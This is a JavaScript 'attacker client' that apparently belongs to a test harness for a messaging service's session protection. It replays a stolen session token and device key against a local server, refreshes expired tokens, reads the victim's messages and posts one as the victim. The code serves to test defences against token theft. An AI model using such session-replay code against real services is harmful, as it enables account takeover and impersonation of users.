// ATTACKER CLIENT — uses ONLY the stolen files: no password, no 2FA, no access to the
// victim's machine. It reuses our open-source client code, like a real attacker could.
// Exit code 0 = attack worked, 1 = rejected.
const fs = require('node:fs');
const path = require('node:path');
const { softwareKey, makeProof } = require('../client/keystore');

const SERVER = process.env.SERVER ?? 'http://127.0.0.1:3000';
const LOOT = path.join(__dirname, 'loot');

function fail(msg) {
  console.log(`[attacker] REJECTED: ${msg}`);
  process.exit(1);
}

const call = (method, route, token, body) => fetch(SERVER + route, {
  method,
  headers: { 'content-type': 'application/json', ...(token && { authorization: `Bearer ${token}` }) },
  body: body && JSON.stringify(body),
});

// Protected mode: the stolen access token has expired, try to get a new one.
async function tryRefresh(sid) {
  const stolenKey = path.join(LOOT, 'device-key.json');
  const hasKey = fs.existsSync(stolenKey);
  console.log(hasKey
    ? '[attacker] found the victim\'s device key in the loot, signing the challenge with it'
    : '[attacker] no device key in the loot, signing the challenge with my own key');
  const key = softwareKey(hasKey ? stolenKey : path.join(LOOT, 'attacker-own-key.json'));
  const { nonce } = await (await call('GET', '/challenge')).json();
  const res = await call('POST', '/refresh', null, { sid, proof: makeProof(key, { purpose: 'refresh', sid, nonce }) });
  if (!res.ok) fail(`POST /refresh -> HTTP ${res.status}`);
  console.log('[attacker] refresh accepted, got a fresh access token');
  return (await res.json()).token;
}

async function main() {
  const stolen = JSON.parse(fs.readFileSync(path.join(LOOT, 'session.json'), 'utf8'));
  let token = stolen.token;
  console.log(`[attacker] stolen ${stolen.mode} session of ${stolen.user}`);

  let read = await call('GET', '/messages', token);
  if (read.status === 401 && stolen.sid) {
    console.log('[attacker] access token expired');
    token = await tryRefresh(stolen.sid);
    read = await call('GET', '/messages', token);
  }
  if (!read.ok) fail(`GET /messages -> HTTP ${read.status}`);
  console.log(`[attacker] read ${(await read.json()).length} messages as ${stolen.user}`);

  const post = await call('POST', '/messages', token, { text: 'Hi! (sent from the attacker machine)' });
  if (!post.ok) fail(`POST /messages -> HTTP ${post.status}`);
  console.log(`[attacker] posted a message as ${stolen.user}`);
}

main();
